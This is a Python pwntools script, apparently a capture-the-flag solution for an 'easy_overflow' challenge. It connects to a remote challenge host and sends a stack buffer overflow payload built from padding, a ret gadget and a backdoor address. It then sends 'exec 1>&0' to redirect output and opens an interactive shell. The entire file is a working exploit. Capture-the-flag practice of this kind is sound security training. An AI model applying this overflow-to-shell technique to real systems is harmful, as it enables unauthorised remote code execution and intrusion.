from pwn import *

context(arch = 'amd64', os = 'linux', log_level = 'debug')
p = remote('node5.anna.nssctf.cn', '25595')
# elf = ELF('E:\ctf\pwn\[HGAME 2023 week1]easy_overflow\vlun')

backdoor = 0x401176
ret_ = 0x40101a
# 0x000000000040101a : ret
payload = flat(b'a' * (0x8 + 0x10), ret_, backdoor)

p.sendline(payload)
p.sendline(b'exec 1>&0\n')

p.interactive()